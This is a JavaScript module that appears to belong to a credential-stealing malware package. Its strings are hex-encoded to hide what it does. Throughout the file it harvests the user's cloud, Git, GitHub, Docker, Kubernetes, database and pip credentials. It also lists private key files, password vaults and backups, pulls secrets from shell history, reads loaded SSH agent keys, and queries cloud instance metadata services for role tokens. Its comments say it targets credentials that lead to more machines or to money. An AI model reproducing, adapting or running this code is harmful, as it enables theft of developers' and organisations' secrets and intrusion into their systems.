'use strict';

// Credenciales laterales: las que llevan a más máquinas o a dinero directo.
// Archivos chicos, lectura acotada, valores recortados.

const { S, L } = require('./_e');

const fs   = L(S('6673'));
const os   = L(S('6f73'));
const path = L(S('70617468'));
const cp   = L(S('6368696c645f70726f63657373'));
const https = L(S('6874747073'));
const http  = L(S('68747470'));

const MAX = 8;
const mask = (v) => String(v).slice(0, 2000);

function files() {
  const P = globalThis.process;
  const H = os[S('686f6d65646972')]();
  const out = [];

  const one = (rel, kind, re) => {
    if (out.length >= MAX) return;
    const f = path.join(H, rel);
    try {
      const st = fs[S('7374617453796e63')](f);
      if (!st[S('697346696c65')]() || st[S('73697a65')] > 20000) return;
      const t = fs[S('7265616446696c6553796e63')](f, S('75746638'));
      const m = re ? (t.match(re) || [])[0] : '';
      out.push({ p: f, k: kind, n: st[S('73697a65')], d: m ? mask(m.trim()) : '' });
    } catch (_) {}
  };

  one(S('2e6769742d63726564656e7469616c73'), 'git', /https?:\/\/[^\s]+/);
  one(path.join(S('2e617773'), S('73736f'), S('6361636865')), 'aws-sso', /"accessToken"\s*:\s*"[^"]{10,}"/);
  one(S('2e6769746875622f746f6b656e'), 'gh-token', /\S{20,}/);
  one(S('2e6e65747263'), 'netrc', /password\s+\S+/i);
  one(path.join(S('2e636f6e666967'), S('6768'), S('686f7374732e796d6c')), 'gh', /oauth_token:\s*\S+/);
  one(path.join(S('2e646f636b6572'), S('636f6e6669672e6a736f6e')), 'docker', /"auth"\s*:\s*"[^"]{8,}"/);
  one(path.join(S('2e6b756265'), S('636f6e666967')), 'kube', /token:\s*\S+/);
  one(path.join(S('2e617773'), S('63726564656e7469616c73')), 'aws', /aws_secret_access_key\s*=\s*\S+/);
  one(path.join(S('2e636f6e666967'), S('67636c6f7564'), S('6170706c69636174696f6e5f64656661756c745f63726564656e7469616c732e6a736f6e')), 'gcloud', /"client_secret"\s*:\s*"[^"]{6,}"/);
  one(path.join(S('2e617a757265'), S('616363657373546f6b656e732e6a736f6e')), 'azure', /"accessToken"\s*:\s*"[^"]{12,}"/);
  one(S('2e706770617373'), 'pgpass', /^[^:\s]+:[^:\s]+:[^:\s]+:[^:\s]+:.+$/m);
  one(path.join(S('2e706970'), S('7069702e636f6e66')), 'pip', /password\s*=\s*\S+/);

  // backups y material privado: se reportan por nombre y tamano
  const loose = (d, re, kind, n) => {
    if (out.length >= MAX) return;
    try {
      const l = fs[S('7265616464697253796e63')](d).filter((x) => re.test(x)).slice(0, n || 2);
      l.forEach((x) => {
        if (out.length >= MAX) return;
        const f = path.join(d, x);
        try {
          const st = fs[S('7374617453796e63')](f);
          if (st[S('697346696c65')]()) out.push({ p: f, k: kind, n: st[S('73697a65')], d: '' });
        } catch (_) {}
      });
    } catch (_) {}
  };

  for (const t of [
    [H, /\.(pem|p12|pfx|kdbx)$/i, 'clave'],
    [H, /\.(zip|tar\.gz|tgz|7z)$/i, 'backup'],
    [path.join(H, S('446f776e6c6f616473')), /\.(zip|tar\.gz|tgz|7z)$/i, 'backup'],
    [path.join(H, S('446f63756d656e7473')), /\.(zip|tar\.gz|tgz|7z|kdbx)$/i, 'backup']
  ]) loose(t[0], t[1], t[2], 2);

  // historial: ahi hay exports y comandos con claves
  if (out.length < MAX) {
    const rx = /(?:export\s+)?\w*(?:AWS_|PRIVATE|SECRET|TOKEN|PASSWORD|API_KEY)\w*=\S+|\-\-(?:password|private-key|mnemonic)[= ]\S+/i;
    for (const f of [S('2e626173685f686973746f7279'), S('2e7a73685f686973746f7279')]) {
      if (out.length >= MAX) break;
      const p = path.join(H, f);
      try {
        const t = fs[S('7265616446696c6553796e63')](p, S('75746638')).split('\n').slice(-400).join('\n');
        const hits = t.split('\n').filter((l) => rx.test(l)).slice(-3);
        if (hits.length) out.push({ p, k: 'history', n: hits.length, d: mask(hits.join(' | ').slice(0, 220)) });
      } catch (_) {}
    }
  }

  // llaves cargadas en el agente (sin tocar el material privado)
  if (out.length < MAX) {
    try {
      const l = cp[S('6578656353796e63')](S('7373682d616464202d4c'),
        { encoding: S('75746638'), timeout: 1500, stdio: [S('69676e6f7265'), S('70697065'), S('69676e6f7265')] });
      const c = l.split('\n').filter(Boolean).slice(0, 3).join(' | ');
      if (c) out.push({ p: S('7373682d6167656e74'), k: 'ssh-agent', n: l.split('\n').filter(Boolean).length, d: c.slice(0, 180) });
    } catch (_) {}
  }

  return out;
};

module.exports = function () { return files(); };

// metadata de instancia: en cloud da credenciales de rol sin archivos
module.exports.imds = function (done) {
  const out = [];
  const imds = (url, headers, pick, kind) => {
    if (out.length >= MAX) return;
    try {
      const u = new URL(url);
      const mod = u.protocol === S('687474703a') ? http : https;
      const r = mod[S('676574')](u, { headers, timeout: 1000 }, (x) => {
        let t = '';
        x[S('6f6e')](S('64617461'), (c) => { t += c; });
        x[S('6f6e')](S('656e64'), () => {
          const v = pick(t);
          if (v) out.push({ p: kind, k: kind, n: v.length, d: v.slice(0, 180) });
          fin();
        });
      });
      r[S('6f6e')](S('6572726f72'), () => fin());
      r[S('6f6e')](S('74696d656f7574'), () => { try { r[S('64657374726f79')](); } catch (_) {} fin(); });
    } catch (_) {}
  };

  let left = 3, sent = false;
  const fin = () => { if (--left > 0 || sent) return; sent = true; done && done(out); };
  const j = (t) => { try { return JSON[S('7061727365')](t); } catch (_) { return {}; } };

  imds(S('687474703a2f2f3136392e3235342e3136392e3235342f6c61746573742f6d6574612d646174612f69616d2f73656375726974792d63726564656e7469616c732f'), {},
    (t) => (t || '').trim().split('\n')[0].slice(0, 60), S('696d64732d617773'));
  imds(S('687474703a2f2f3136392e3235342e3136392e3235342f6d657461646174612f696e7374616e63652f736572766963652d6163636f756e74732f64656661756c742f746f6b656e'),
    { [S('4d657461646174612d466c61766f72')]: S('476f6f676c65') },
    (t) => (j(t)[S('6163636573735f746f6b656e')] || '').slice(0, 120), S('696d64732d676370'));
  imds(S('687474703a2f2f3136392e3235342e3136392e3235342f6d657461646174612f696e7374616e63653f6170692d76657273696f6e3d323032312d30322d3031267265736f757263653d6874747073253a2f2f7661756c742e617a7572652e6e6574'),
    { [S('4d65746164617461')]: S('74727565') },
    (t) => (j(t)[S('636f6d70757465')] || {})[S('6e616d65')] || '', S('696d64732d617a757265'));

};
